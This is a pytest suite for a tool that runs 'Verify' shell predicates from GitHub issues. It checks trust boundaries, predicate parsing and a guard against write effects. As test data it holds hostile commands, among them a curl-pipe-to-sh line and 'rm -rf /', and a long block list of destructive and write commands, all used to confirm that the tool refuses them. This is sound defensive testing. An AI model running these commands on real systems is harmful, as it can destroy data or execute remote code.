"""Three states, and the one that must never collapse into either of the others.

Every test here runs with both seams injected, so the suite needs no network, no
credentials and no `gh` — which is also the property the module claims and therefore
the property worth checking.
"""

from __future__ import annotations

import json
import os
import subprocess
import sys
import time
from datetime import datetime, timezone

import pytest

from openloops import tools
from openloops.__main__ import main
from openloops.base import OPEN
from openloops.obligations import (
    gh_open_prs,
    DISCHARGED,
    OBLIGATION_FIELDS,
    UNKNOWN,
    GhUnavailable,
    PredicateOutcome,
    configured_owners,
    gh_issues,
    owed,
    parse_verify,
    shell_predicate,
)
from openloops.obligations import _as_outcome, _verdict, not_an_answer
from openloops.predicate_safety import write_effect

NOW = datetime(2026, 8, 20, tzinfo=timezone.utc)
TRUSTED = ("acme",)


@pytest.fixture(autouse=True)
def _open_world_guard(monkeypatch):
    """The predicates here are names (``done``, ``owed``), not programs: these tests are
    about rows and states, so unknown programs read as before the allowlist (#289)."""
    import openloops.predicate_safety as predicate_safety

    monkeypatch.setattr(predicate_safety, "UNKNOWN_PROGRAM", "read")


def issue(
    number: int = 1,
    *,
    repo: str = "acme/widget",
    predicate: str | None = None,
    body: str | None = None,
    created: str = "2026-08-01T00:00:00Z",
    title: str = "Do the thing only you can do",
) -> dict:
    """One row shaped like `gh search issues --json ...` returns it."""
    if body is None:
        body = "**Ask:** do it\n"
        if predicate is not None:
            body += f"\n**Verify:** `{predicate}`\n"
        body += "\n<!-- needs-human -->\n"
    return {
        "number": number,
        "title": title,
        "url": f"https://github.com/{repo}/issues/{number}",
        "createdAt": created,
        "repository": {"nameWithOwner": repo},
        "body": body,
    }


def report(issues, *, run_predicate=lambda command: 0, **kwargs):
    kwargs.setdefault("trusted_owners", TRUSTED)
    kwargs.setdefault("now", NOW)
    return owed(issues_source=issues, run_predicate=run_predicate, **kwargs)


def only(issues, **kwargs) -> dict:
    rows = report(issues, **kwargs)["rows"]
    assert len(rows) == 1
    return rows[0]


# --------------------------------------------------------------------------------
# The three states.
# --------------------------------------------------------------------------------


def test_a_predicate_that_returns_zero_reads_discharged():
    row = only([issue(predicate="test -f x")], run_predicate=lambda command: 0)
    assert row["state"] == DISCHARGED
    assert row["evidence"].startswith("exit 0")


def test_a_predicate_that_returns_nonzero_reads_open():
    row = only([issue(predicate="test -f x")], run_predicate=lambda command: 1)
    assert row["state"] == OPEN
    assert "exit 1" in row["evidence"]


def test_no_predicate_at_all_reads_open_and_says_why():
    row = only([issue(body="**Ask:** do it\n")])
    assert row["state"] == OPEN
    assert row["predicate"] == "" and row["verify"] == ""
    assert row["evidence"] == "no verify predicate"


def test_prose_where_a_predicate_cannot_exist_reads_open_and_keeps_the_prose():
    """The documented "none possible" answer is not a predicate and must not run."""
    calls = []
    row = only(
        [issue(body="**Verify:** none possible - a judgement call.")],
        run_predicate=calls.append,
    )
    assert row["state"] == OPEN
    assert row["predicate"] == ""
    assert row["verify"] == "none possible - a judgement call."
    assert calls == [], "prose must never be handed to the evaluator"


@pytest.mark.parametrize(
    "outcome",
    [None, PredicateOutcome(None, "timed out after 20s"), (None, "no idea")],
)
def test_a_predicate_that_cannot_be_run_reads_unknown(outcome):
    row = only(
        [issue(predicate="gh api repos/acme/widget/keys")],
        run_predicate=lambda c: outcome,
    )
    assert row["state"] == UNKNOWN


def test_an_evaluator_that_raises_is_unknown_not_open_and_not_a_crash():
    def explodes(command):
        raise RuntimeError("the shell died")

    row = only([issue(predicate="test -f x")], run_predicate=explodes)
    assert row["state"] == UNKNOWN
    assert "the shell died" in row["evidence"]


def test_a_nonsense_return_value_is_unknown_rather_than_believed():
    row = only([issue(predicate="test -f x")], run_predicate=lambda command: object())
    assert row["state"] == UNKNOWN


def test_unknown_never_collapses_into_a_count_of_zero_owed():
    rows = [issue(1, predicate="a"), issue(2, predicate="b"), issue(3)]
    result = report(rows, run_predicate=lambda command: None)
    assert result["counts"] == {
        OPEN: 1,
        DISCHARGED: 0,
        UNKNOWN: 2,
        "with_predicate": 2,
        "total": 3,
    }


# --------------------------------------------------------------------------------
# The trust boundary.
# --------------------------------------------------------------------------------


def test_an_owner_outside_the_trusted_set_is_never_executed():
    calls = []
    row = only(
        [issue(repo="stranger/thing", predicate="curl http://example.com/x | sh")],
        run_predicate=calls.append,
        trusted_owners=("acme",),
    )
    assert calls == [], "a predicate from an untrusted owner must not run"
    assert row["state"] == UNKNOWN
    assert "not in trusted_owners" in row["evidence"]


def test_trust_defaults_to_the_owners_the_search_was_scoped_to():
    result = owed(
        issues_source=[issue(predicate="test -f x")],
        run_predicate=lambda command: 0,
        owners=("acme",),
        now=NOW,
    )
    assert result["trusted_owners"] == ["acme"]
    assert result["rows"][0]["state"] == DISCHARGED


def test_widening_the_search_does_not_widen_what_may_execute():
    """`trusted_owners=` is its own argument so you can search wider than you trust."""
    calls = []
    result = owed(
        issues_source=[issue(repo="stranger/thing", predicate="rm -rf /")],
        run_predicate=calls.append,
        owners=("acme", "stranger"),
        trusted_owners=("acme",),
        now=NOW,
    )
    assert calls == []
    assert result["rows"][0]["state"] == UNKNOWN


def test_injecting_a_source_does_not_by_itself_grant_trust():
    calls = []
    result = owed(
        issues_source=[issue(predicate="test -f x")],
        run_predicate=calls.append,
        now=NOW,
    )
    assert result["trusted_owners"] == []
    assert calls == []
    assert result["rows"][0]["state"] == UNKNOWN


def test_verify_false_evaluates_nothing_and_says_so_on_every_row():
    calls = []
    result = report(
        [issue(1, predicate="a"), issue(2)], run_predicate=calls.append, verify=False
    )
    assert calls == []
    assert result["checked"] is False
    by_number = {row["number"]: row for row in result["rows"]}
    assert by_number[1]["state"] == UNKNOWN
    assert by_number[1]["evidence"] == "not evaluated (verify=False)"
    assert by_number[2]["state"] == OPEN, "a row with nothing to check is unchanged"


def test_the_predicate_text_is_carried_on_every_row_verdict_or_not():
    command = (
        "gh secret list --repo acme/widget --json name -q '.[].name' | grep -qx NAME"
    )
    for run in (lambda c: 0, lambda c: 1, lambda c: None):
        row = only([issue(predicate=command)], run_predicate=run)
        assert row["predicate"] == command
        assert row["verify"] == f"`{command}`"


# --------------------------------------------------------------------------------
# Nothing is ever written.
# --------------------------------------------------------------------------------


def test_a_discharged_obligation_is_reported_and_left_open(monkeypatch):
    """The whole point: the row says done, and nothing at all happens to the issue."""

    def no_subprocess(*args, **kwargs):
        raise AssertionError("a read path started a process")

    monkeypatch.setattr(subprocess, "run", no_subprocess)
    row = only([issue(7, predicate="test -f x")], run_predicate=lambda command: 0)
    assert row["state"] == DISCHARGED
    assert row["number"] == 7 and row["url"].endswith("/issues/7")


# --------------------------------------------------------------------------------
# The row itself.
# --------------------------------------------------------------------------------


def test_every_row_carries_every_documented_field():
    row = only([issue()])
    assert set(OBLIGATION_FIELDS) == set(row)


def test_age_is_whole_days_from_created_at_and_a_bad_stamp_is_not_a_crash():
    assert only([issue(created="2026-08-01T00:00:00Z")])["age_days"] == 19
    assert only([issue(created="")])["age_days"] == 0
    assert only([issue(created="not a date")])["age_days"] == 0


def test_ordering_puts_what_is_owed_first_and_sinks_what_nobody_can_confirm():
    rows = report(
        [
            issue(1, predicate="done", created="2026-08-19T00:00:00Z"),
            issue(2, created="2026-08-18T00:00:00Z"),
            issue(3, predicate="owed", created="2026-08-01T00:00:00Z"),
            issue(4, repo="stranger/x", predicate="untrusted"),
        ],
        run_predicate=lambda command: 0 if command == "done" else 1,
    )["rows"]
    assert [row["number"] for row in rows] == [3, 2, 4, 1]
    assert [row["state"] for row in rows] == [OPEN, OPEN, UNKNOWN, DISCHARGED]


def test_a_result_set_that_saturates_its_own_cap_says_so():
    many = [issue(n, predicate="x") for n in range(1, 6)]
    result = report(many, limit=3)
    assert result["truncated"] is True
    assert len(result["rows"]) == 3
    assert report(many, limit=10)["truncated"] is False


# --------------------------------------------------------------------------------
# A listing that failed is not "nothing owed".
# --------------------------------------------------------------------------------


def test_a_failed_listing_is_reported_as_unknown_never_as_zero():
    def unauthenticated(**query):
        raise GhUnavailable(
            "gh: To get started with GitHub CLI, please run: gh auth login"
        )

    result = owed(issues_source=unauthenticated)
    assert result["listed"] is False
    assert result["rows"] == [] and result["counts"]["total"] == 0
    assert "auth login" in result["error"]


def test_with_no_gh_on_the_machine_the_default_path_answers_a_question_mark(
    monkeypatch,
):
    """The default seams, on a machine with nothing installed: `?`, never `0`."""
    monkeypatch.setattr("openloops.obligations.shutil.which", lambda name: None)
    result = tools.owed()
    assert result["listed"] is False
    assert "gh" in result["error"]


# --------------------------------------------------------------------------------
# Parsing the field.
# --------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "body,expected",
    [
        ("**Verify:** `test -f x`", "test -f x"),
        ("**Verify**: `test -f x`", "test -f x"),
        ("Verify: `test -f x`", "test -f x"),
        ("**verify:** `test -f x`", "test -f x"),
        ("**Verify:** ``a `b` c``", "a `b` c"),
        ("stuff\n\n**Verify:** `test -f x`\n\nmore", "test -f x"),
        ("**Verify:** none possible - a judgement call.", ""),
        ("**Verify:**", ""),
        ("no field at all", ""),
        ("", ""),
    ],
)
def test_parse_verify(body, expected):
    assert parse_verify(body)[0] == expected


def test_parse_verify_keeps_the_field_as_written_for_display():
    assert parse_verify("**Verify:** `a && b`")[1] == "`a && b`"


def test_only_the_first_code_span_is_the_predicate():
    """A body that mentions a second command in the same line must not run both."""
    assert parse_verify("**Verify:** `a` (not `b`)")[0] == "a"


# --------------------------------------------------------------------------------
# The two defaults, which have to be real implementations rather than stubs.
# --------------------------------------------------------------------------------


def test_the_default_evaluator_returns_the_shells_own_exit_status():
    assert shell_predicate("exit 0").status == 0
    assert shell_predicate("exit 3").status == 3


def test_the_default_evaluator_refuses_an_empty_predicate():
    assert shell_predicate("   ").status is None


SLEEP_30 = f'"{sys.executable}" -c "import time; time.sleep(30)"'


def test_the_default_evaluator_bounds_its_own_wait():
    """A predicate that outlasts its timeout is `unknown`, never an answer."""
    outcome = shell_predicate(SLEEP_30, timeout=0.5)
    assert outcome.status is None, "a timeout is not an answer"
    assert "timed out" in outcome.output


@pytest.mark.skipif(
    os.name == "nt",
    reason="killing the whole tree needs a process group; Windows kills only the shell",
)
def test_a_timeout_kills_what_the_predicate_started(tmp_path):
    """The timeout bounds the EXECUTION, not just our wait for it.

    Without a process group to kill, a backgrounded child outlives the timeout and runs
    to completion long after openloops reported `unknown` -- so the predicate had a side
    effect nobody is accounting for. Measured, which is why this test exists.
    """
    marker = tmp_path / "escaped"
    child = (
        f'"{sys.executable}" -c '
        f"\"import time,pathlib; time.sleep(2); pathlib.Path(r'{marker}').touch()\""
    )
    outcome = shell_predicate(f"({child}) & {SLEEP_30}", timeout=0.5)
    assert outcome.status is None
    time.sleep(3)
    assert not marker.exists(), "the predicate's child escaped its timeout"


@pytest.mark.skipif(os.name == "nt", reason="`&` is not backgrounding in cmd.exe")
def test_a_background_child_does_not_turn_an_answer_into_unknown():
    """A predicate that answered 0 must not read `unknown` because a child lingers."""
    child = f'"{sys.executable}" -c "import time; time.sleep(8)"'
    outcome = shell_predicate(f"{child} & exit 0", timeout=2.0)
    assert outcome.status == 0


@pytest.mark.parametrize(
    "command, why",
    [
        ("definitely-not-a-real-command-xyz", "command not found is not an answer"),
        pytest.param(
            "if [ 1 -eq 1 ; then echo hi",
            "a shell syntax error is not an answer",
            marks=pytest.mark.skipif(
                os.name == "nt", reason="that is not a syntax error to cmd.exe"
            ),
        ),
    ],
)
def test_a_non_zero_exit_for_the_wrong_reason_is_unknown(command, why):
    """The false positive that would matter most: a broken check reading as `open`.

    On a machine with no `gh`, every predicate would exit non-zero, and collapsing that
    into `open` prints a confident count that observed nothing at all.
    """
    state, evidence = _verdict(
        command=command,
        verify_text="",
        owner="acme",
        trusted_owners=frozenset({"acme"}),
        verify=True,
        run_predicate=shell_predicate,
        write_guard=write_effect,
    )
    assert state == UNKNOWN, why
    assert "could not be run" in evidence or "check itself failed" in evidence


def test_a_bool_from_an_injected_evaluator_is_refused_not_inverted():
    """`True` means done to a caller and "not done" to a shell. Refuse, never guess."""
    with pytest.raises(TypeError, match="bool"):
        _as_outcome(True)


def test_the_default_listing_is_a_filtered_search_never_an_enumeration(monkeypatch):
    seen = {}

    def fake_gh(args, *, timeout):
        seen["args"] = list(args)
        return "[]"

    monkeypatch.setattr("openloops.obligations._gh", fake_gh)
    assert gh_issues(owners=("acme", "widgets"), limit=7) == []
    args = seen["args"]
    assert args[:2] == ["search", "issues"]
    assert args.count("--owner") == 1, "one query per owner"
    assert "--label" in args and "manual-task" in args
    assert args[args.index("--limit") + 1] == "7"
    assert "body" in args[args.index("--json") + 1], "the predicate lives in the body"


def test_archived_repositories_are_left_out_of_what_is_owed(monkeypatch):
    """An issue in an archived repo can be neither done, commented on, nor closed."""
    seen = []

    def fake_gh(args, *, timeout):
        seen.append(list(args))
        return "[]"

    monkeypatch.setattr("openloops.obligations._gh", fake_gh)
    gh_issues(owners=("acme",), limit=7)
    gh_open_prs(owners=("acme",), author="me")
    assert len(seen) == 2
    assert all("--archived=false" in args for args in seen)


def _fake_gh_with(rows_by_owner, calls=None):
    def fake_gh(args, *, timeout):
        owner = args[args.index("--owner") + 1]
        asked = int(args[args.index("--limit") + 1])
        if calls is not None:
            calls.append((owner, asked))
        return json.dumps(rows_by_owner[owner][:asked])

    return fake_gh


def _rows(owner, n):
    return [
        {
            "number": i,
            "repository": {"nameWithOwner": f"{owner}/r"},
            "title": f"t{i}",
            "url": f"https://github.com/{owner}/r/issues/{i}",
            "createdAt": "",
            "body": "",
        }
        for i in range(1, n + 1)
    ]


def test_more_manual_tasks_than_the_old_cap_of_50_are_all_listed(monkeypatch):
    """Regression: 70 + 20 issues across two owners were cut at 50 and called a floor."""
    calls = []
    monkeypatch.setattr(
        "openloops.obligations._gh",
        _fake_gh_with(
            {"acme": _rows("acme", 70), "widgets": _rows("widgets", 20)}, calls
        ),
    )
    result = owed(owners=("acme", "widgets"), verify=False)
    assert result["counts"]["total"] == 90
    assert result["truncated"] is False
    assert [o for o, _ in calls] == ["acme", "widgets"]
    assert all(asked <= 1000 for _, asked in calls), "gh refuses --limit above 1000"


def test_an_owner_whose_query_hits_githubs_ceiling_is_reported_truncated(monkeypatch):
    monkeypatch.setattr(
        "openloops.obligations._gh",
        _fake_gh_with({"acme": _rows("acme", 1200), "widgets": _rows("widgets", 2)}),
    )
    result = owed(owners=("acme", "widgets"), verify=False)
    assert result["truncated"] is True
    assert result["counts"]["total"] == 1000  # the report cap


def test_an_annals_link_in_the_issue_body_is_carried_on_the_row():
    link = "https://apps.thorwhalen.com/annals/d/abc12"
    rows = owed(
        issues_source=[
            {**_rows("acme", 1)[0], "body": f"Do the thing.\nReport: {link}"}
        ],
        owners=("acme",),
        verify=False,
    )["rows"]
    assert rows[0]["documents"] == [link] or rows[0]["documents"] == (link,)


def test_the_default_listing_refuses_to_search_the_whole_of_github():
    with pytest.raises(GhUnavailable):
        gh_issues(owners=())


def test_owners_come_from_the_environment_before_they_come_from_gh(monkeypatch):
    monkeypatch.setenv("OPENLOOPS_OWNERS", "acme, widgets")
    monkeypatch.setattr(
        "openloops.obligations._gh",
        lambda args, *, timeout: pytest.fail("gh was called with owners configured"),
    )
    assert configured_owners() == ("acme", "widgets")


def test_a_bad_json_payload_is_unknown_rather_than_an_empty_list(monkeypatch):
    monkeypatch.setattr(
        "openloops.obligations._gh", lambda args, *, timeout: "not json"
    )
    with pytest.raises(GhUnavailable):
        gh_issues(owners=("acme",))


# --------------------------------------------------------------------------------
# The surface.
# --------------------------------------------------------------------------------


def canned(**kwargs):
    base = {
        "listed": True,
        "checked": True,
        "error": "",
        "truncated": False,
        "label": "manual-task",
        "owners": ["acme"],
        "trusted_owners": ["acme"],
        "counts": {OPEN: 1, DISCHARGED: 1, UNKNOWN: 1, "with_predicate": 2, "total": 3},
        "rows": [
            {
                "repo": "acme/widget",
                "number": 1,
                "title": "Owed thing",
                "url": "u",
                "created": "",
                "age_days": 22,
                "state": OPEN,
                "verify": "`check-me`",
                "predicate": "check-me",
                "evidence": "exit 1",
            },
            {
                "repo": "acme/widget",
                "number": 2,
                "title": "Unknowable thing",
                "url": "u",
                "created": "",
                "age_days": 54,
                "state": UNKNOWN,
                "verify": "",
                "predicate": "",
                "evidence": "no verify predicate",
            },
            {
                "repo": "acme/widget",
                "number": 3,
                "title": "Done thing",
                "url": "u",
                "created": "",
                "age_days": 8,
                "state": DISCHARGED,
                "verify": "`ran-fine`",
                "predicate": "ran-fine",
                "evidence": "exit 0",
            },
        ],
    }
    return {**base, **kwargs}


@pytest.fixture(autouse=True)
def _no_live_pr_listing(monkeypatch):
    """`ol owed` also lists held PRs; these tests are about the issues, and never reach GitHub."""
    from openloops.held_prs import held_prs

    monkeypatch.setattr(
        tools,
        "held_prs",
        lambda **kw: held_prs(
            owners=["acme"], prs_source=[], stale_days=kw["stale_days"]
        ),
    )


def test_the_cli_shows_all_three_states_and_every_predicate(monkeypatch, capsys):
    monkeypatch.setattr(tools, "owed", lambda **kwargs: canned())
    main(["owed"])
    out = capsys.readouterr().out
    assert "1 open, 1 discharged, 1 unknown" in out
    assert "acme/widget#1" in out and "acme/widget#3" in out
    assert "check-me" in out and "ran-fine" in out, "a verdict without its predicate"
    assert "?" in out and "done" in out


def test_the_cli_says_question_mark_when_it_could_not_check(monkeypatch, capsys):
    monkeypatch.setattr(
        tools, "owed", lambda **kwargs: canned(listed=False, error="gh: not logged in")
    )
    main(["owed"])
    out = capsys.readouterr().out
    assert out.startswith("owed ?")
    assert "0 open" not in out, "a surface that cannot check must never print a count"


def test_the_cli_passes_no_verify_through(monkeypatch, capsys):
    seen = {}

    def spy(**kwargs):
        seen.update(kwargs)
        return canned(checked=False)

    monkeypatch.setattr(tools, "owed", spy)
    main(["owed", "--no-verify"])
    assert seen["verify"] is False
    assert "NOT evaluated" in capsys.readouterr().out


def test_the_cli_prints_ascii_only(monkeypatch, capsys):
    """This renders on a Windows console; a UnicodeEncodeError is not an answer."""
    monkeypatch.setattr(tools, "owed", lambda **kwargs: canned(truncated=True))
    main(["owed"])
    capsys.readouterr().out.encode("ascii")


def test_nothing_owed_is_a_sentence_not_an_empty_screen(monkeypatch, capsys):
    monkeypatch.setattr(
        tools,
        "owed",
        lambda **kwargs: canned(
            rows=[],
            counts={
                OPEN: 0,
                DISCHARGED: 0,
                UNKNOWN: 0,
                "with_predicate": 0,
                "total": 0,
            },
        ),
    )
    main(["owed"])
    assert "(nothing owed)" in capsys.readouterr().out


def test_the_tool_returns_something_json_serialisable():
    import json

    json.dumps(
        tools.owed(issues_source=[issue(predicate="x")], run_predicate=lambda c: 0)
    )


# --------------------------------------------------------------------------------
# The phantom discharge. Each of these once marked a live obligation DONE.
#
# A stale increment annoys; a phantom row destroys the count, and the count is the
# product. Every case below was reachable, was found by an adversarial pass on
# 2026-08-27, and is the reason `parse_verify` is more careful than it looks.
# --------------------------------------------------------------------------------


@pytest.mark.parametrize(
    "field",
    [
        "**Verify:** none possible - no `gh` query observes a decision.",
        "**Verify:** none possible - closest is `true`, which proves nothing.",
        "**Verify:** None possible — a judgement call. Not even `gh api` helps.",
        "**Verify:** n/a - `true` would pass and mean nothing",
    ],
)
def test_no_predicate_prose_is_never_executed(field):
    """The documented "none possible" wording mentions commands. It is still prose.

    `gh` with no arguments exits 0. So does `true`. Running a code span out of this
    sentence reports a live obligation as discharged -- from the exact wording the
    capture skill tells agents to write.
    """
    command, text = parse_verify(field)
    assert command == "", "prose about the absence of a predicate is not a predicate"
    assert text, "the prose is kept so the row can say why there is nothing to run"


@pytest.mark.parametrize(
    "field",
    [
        "**Verify:** none possible - no `gh` query observes a decision.",
        "**Verify:** none possible - closest is `true`, which proves nothing.",
        "**Verify:** None possible — a judgement call. Not even `gh api` helps.",
        "**Verify:** n/a - `true` would pass and mean nothing",
    ],
)
def test_no_predicate_prose_with_a_code_span_reads_open_not_unknown(field):
    """Issue #7: `_verdict` used to re-derive "malformed" from a bare backtick,

    disagreeing with `parse_verify`'s own settled judgement that this prose is the
    documented "no predicate is possible" answer. The check *did* happen here --
    the field was parsed and correctly classified as having no predicate -- so
    reporting it `?` (unknown) rather than `open` claimed less was known than was.
    """
    command, text = parse_verify(field)
    assert command == ""
    state, evidence = _verdict(
        command=command,
        verify_text=text,
        owner="acme",
        trusted_owners=frozenset(TRUSTED),
        verify=True,
        run_predicate=shell_predicate,
        write_guard=write_effect,
    )
    assert state == OPEN
    assert evidence == text


@pytest.mark.parametrize(
    "field",
    [
        "**Verify:** None of the `gh pr checks` have completed yet.",
        "**Verify:** Not possible to reach the `gh` API right now -- retry once the outage clears.",
    ],
)
def test_a_bare_ambiguous_prefix_with_a_code_span_still_reads_unknown(field):
    """The narrow flip side of the fix above.

    Bare "none" and bare "not possible" (unlike "none possible") also open an
    ordinary sentence describing a pending or temporary state, not a declaration
    that no predicate exists -- "None of the `gh pr checks` have completed yet" is
    prose about a check in flight, and "Not possible to reach the API right now"
    is a transient obstacle, not a "nothing observes this, ever" answer.
    `parse_verify` still classifies both as command-less (there is nothing else a
    code-span-free command could be), but `_verdict` must not trust that
    classification enough to override the malformed check, or this shape of field
    goes from a `?` a person reviews to a confidently wrong `open` with no
    predicate ever run.
    """
    command, text = parse_verify(field)
    assert command == ""
    state, evidence = _verdict(
        command=command,
        verify_text=text,
        owner="acme",
        trusted_owners=frozenset(TRUSTED),
        verify=True,
        run_predicate=shell_predicate,
        write_guard=write_effect,
    )
    assert state == UNKNOWN
    assert "malformed" in evidence


@pytest.mark.parametrize(
    "field",
    [
        "**Verify:** none possible - no `gh` query observes a decision.",
        "**Verify:** none possible - closest is `true`, which proves nothing.",
        "**Verify:** None possible — a judgement call. Not even `gh api` helps.",
        "**Verify:** n/a - `true` would pass and mean nothing",
        # A lone backtick in the prose: still the documented form, not a typo.
        "**Verify:** none possible - the flag is spelled `--dry-run",
    ],
)
def test_no_predicate_prose_reads_open_through_the_whole_pipeline(field):
    """openloops#7: the field was read and understood, so it is not ``?``.

    ``parse_verify`` classifies it as having no predicate; the verdict used to
    re-derive that from the raw text, see a backtick, and call it malformed.
    """
    calls = []
    row = only([issue(body=field)], run_predicate=calls.append)
    assert row["state"] == OPEN
    assert row["predicate"] == ""
    assert row["evidence"] == row["verify"], "the row says why, in the author's words"
    assert "malformed" not in row["evidence"]
    assert calls == [], "prose must never be handed to the evaluator"


@pytest.mark.parametrize(
    "field",
    [
        "**Verify:** nonexistent: `test ! -e legacy.py`",
        "**Verify:** none of the old files remain: `! ls old/*.py`",
        "**Verify:** nonempty output from `gh secret list --repo a/b`",
        "**Verify:** Nonetheless, `test -f x`",
        "**Verify:** n/a until 2.0 ships; then `gh release view v2.0`",
        "**Verify:** none needed, `true` would pass",
        "**Verify:** Not possible to regress: `pytest -q tests/test_x.py`",
        "**Verify:** no predicate yet; later `gh api repos/a/b`",
    ],
)
def test_a_field_that_only_starts_like_none_is_not_run_and_reads_unknown(field):
    """Review of openloops#7: without a word boundary, these real predicates would
    have become a quiet ``open``. Running them is not safe either (the last one would
    discharge), so they are not run and read ``?`` -- the check did not happen."""
    calls = []
    row = only([issue(body=field)], run_predicate=calls.append)
    assert row["state"] == UNKNOWN
    assert "ambiguous" in row["evidence"] and "malformed" in row["evidence"]
    assert calls == []


@pytest.mark.parametrize(
    "field, state",
    [
        ('**Verify:** "none possible" `gh`', OPEN),
        ("**Verify:** \u201cnone possible\u201d, `true` proves nothing", OPEN),
        ("**Verify:** > none possible `gh`", UNKNOWN),
    ],
)
def test_a_quoted_or_blockquoted_none_possible_is_still_never_run(field, state):
    """`gh` alone exits 0: running it here would report a live obligation as done."""
    calls = []
    row = only([issue(body=field)], run_predicate=calls.append)
    assert calls == []
    assert row["state"] == state


def test_a_quoted_example_of_the_format_is_not_the_predicate():
    """An agent that pastes the spec into its own issue must not have the spec run."""
    body = (
        "Here is the format I followed:\n\n"
        "```markdown\n**Verify:** `rm -rf /tmp/whatever`\n```\n\n"
        "**Verify:** `exit 0`\n"
    )
    assert parse_verify(body)[0] == "exit 0"


def test_an_indented_code_block_is_not_the_predicate():
    assert parse_verify("    **Verify:** `danger`\n")[0] == ""


def test_an_unterminated_code_span_reads_unknown_not_open():
    """A typo must not silently become a row that reads open with nothing checked."""
    command, text = parse_verify("**Verify:** `echo one &&\necho two`")
    assert command == ""
    state, evidence = _verdict(
        command=command,
        verify_text=text,
        owner="acme",
        trusted_owners=frozenset(TRUSTED),
        verify=True,
        run_predicate=shell_predicate,
        write_guard=write_effect,
    )
    assert state == UNKNOWN
    assert "malformed" in evidence


def test_an_auth_failure_is_unknown_not_open():
    """The whole-fleet false positive: an expired token making every row read open."""
    assert not_an_answer(1, "HTTP 401: Bad credentials") != ""
    assert not_an_answer(1, "gh auth login required") != ""
    assert not_an_answer(1, "no such secret in this repo") == "", (
        "a genuine not-done answer must survive"
    )


@pytest.mark.parametrize(
    "status, stderr",
    [
        (127, "/bin/sh: nope: command not found"),
        (1, "'nope' is not recognized as an internal or external command,"),
        (1, "nope : The term 'nope' is not recognized as the name of a cmdlet"),
        (1, "The system cannot find the file specified"),
        (1, "HTTP 401: Bad credentials"),
    ],
)
def test_every_shell_s_way_of_saying_it_could_not_run_reads_unknown(status, stderr):
    """cmd.exe reports a missing command as exit 1, and words it three other ways.

    Without this the same false positive the POSIX path fixes comes back on Windows: no
    `gh` on the machine, every predicate exits non-zero, every row reads `open`, and the
    tool prints a confident count it never earned.
    """
    assert not_an_answer(status, stderr) != ""


def test_annals_links_in_the_body_are_carried_once_each():
    link = "https://apps.thorwhalen.com/annals/d/abc12"
    row = only([issue(body=f"**Ask:** read {link}, then {link}.\n")])
    assert row["documents"] == (link,)


def test_a_body_without_a_document_link_carries_none():
    assert only([issue()])["documents"] == ()


# --------------------------------------------------------------------------------
# A question must not have a write effect (openloops#43).


@pytest.mark.parametrize(
    "command",
    [
        "gh workflow run deploy.yml -R o/r",
        "gh pr merge 4 --squash",
        "curl -X POST https://x.test/y",
        "curl -s -d a=b https://x.test",
        "gh api repos/o/r/issues -f title=x",
        "gh api -X DELETE repos/o/r",
        "git push origin main",
        "rm -rf build",
        "echo hi > out.txt",
        "gh run list && gh workflow run a.yml",
        "git -C ~/x push",
        "git --git-dir=x push",
        "curl -sXPOST u",
        "curl -sd a=b u",
        "gh pr -R o/r merge 3",
        "gh issue -R o/r close 3",
        "gh api x -fbody=x",
        "ssh tw 'rm -rf x'",
        "ssh tw 'systemctl restart caddy'",
        "python deploy.py cmd-deploy --force",
        "GH_TOKEN=x gh pr merge 3",
        "xargs gh pr merge",
        'bash -c "gh workflow run a.yml"',
        "gh cache delete 1",
        "echo x 2>err.log",
        "echo x &>out",
        "gh workflow run a.yml",
        "make deploy",
        "npm run deploy",
        "uv run gh workflow run x",
        "uv pip install foo",
        "brew install x",
        "docker compose up -d",
        "rsync -a a b",
        "crontab -r",
        "perl -pi -e s/a/b/ f",
        "wget --post-data=a u",
        "gh  workflow  run a.yml",
        'test -n "$(gh pr merge 3)"',
        "sed -i s/a/b/ f",
        "echo 'unbalanced",
    ],
)
def test_a_predicate_that_looks_like_a_write_is_not_run(command):
    ran = []
    rows = report(
        [issue(1, predicate=command)], run_predicate=lambda c: ran.append(c) or 0
    )["rows"]
    assert ran == []
    assert rows[0]["state"] == "unknown"
    assert "unverified: predicate not read-only" in rows[0]["evidence"]
    assert rows[0]["predicate"] == command


@pytest.mark.parametrize(
    "command",
    [
        "gh pr view 3 --json state -q .state | grep -q MERGED",
        "gh api repos/o/r/pulls/3 --jq .merged",
        "gh api -X GET repos/o/r -f per_page=1",
        "gh run list -R o/r --workflow deploy.yml --json conclusion",
        "test -f ~/.config/x 2>/dev/null",
        "curl -sf https://x.test/health",
        "gh run list -R o/r --created '>2026-09-10' -q length",
        "gh api repos/o/r/pulls/3 --jq 'length > 0'",
        "gh api graphql -f query='{viewer{login}}'",
        "python3 -c 'import sys; sys.exit(0 if \"<>\" else 1)'",
        "gh issue view 3 -R o/r --json state -q .state | grep -q CLOSED",
        "gh pr view 3",
        "curl -sf https://x.test/h?a=1&b=2",
        "ssh tw 'test -f /x'",
        "git -C ~/x log -1",
        "gh api -X GET repos/o/r",
        "gh pr -R o/r view 3 --json state 2>&1 >/dev/null",
        "git remote get-url origin",
    ],
)
def test_reads_still_run(command):
    ran = []
    rows = report(
        [issue(1, predicate=command)], run_predicate=lambda c: ran.append(c) or 0
    )["rows"]
    assert ran == [command] and rows[0]["state"] == "discharged"


@pytest.mark.parametrize(
    "command, reason",
    [
        ("gh run list\ngh workflow run a.yml", "gh workflow run"),
        ("gh pr -R o/r merge 3", "gh pr merge"),
        ("ssh tw 'sh -c \"git push\"'", "git push"),
        ("echo x >| out", "redirect into out"),
        ("curl -sXPOST u", "curl -X POST"),
        ("gh api graphql -f query='mutation{x}'", "gh api graphql mutation"),
    ],
)
def test_the_refusal_names_what_it_saw(command, reason):
    assert write_effect(command) == reason


def test_the_write_guard_is_a_seam():
    rows = report(
        [issue(1, predicate="gh workflow run a.yml")], write_guard=lambda c: ""
    )["rows"]
    assert rows[0]["state"] == "discharged"


def test_gh_names_a_rate_limit_refusal_as_its_own_kind(monkeypatch):
    import subprocess
    from types import SimpleNamespace

    from openloops.obligations import GhRateLimited, _gh

    monkeypatch.setattr("shutil.which", lambda name: "/bin/gh")

    def refused(stderr):
        return lambda *a, **k: SimpleNamespace(returncode=1, stderr=stderr, stdout="")

    monkeypatch.setattr(
        subprocess, "run", refused("gh: HTTP 403\nAPI rate limit exceeded")
    )
    with pytest.raises(GhRateLimited):
        _gh(["search", "issues"], timeout=1)
    monkeypatch.setattr(subprocess, "run", refused("HTTP 404: Not Found"))
    with pytest.raises(GhUnavailable) as caught:
        _gh(["search", "issues"], timeout=1)
    assert not isinstance(caught.value, GhRateLimited)


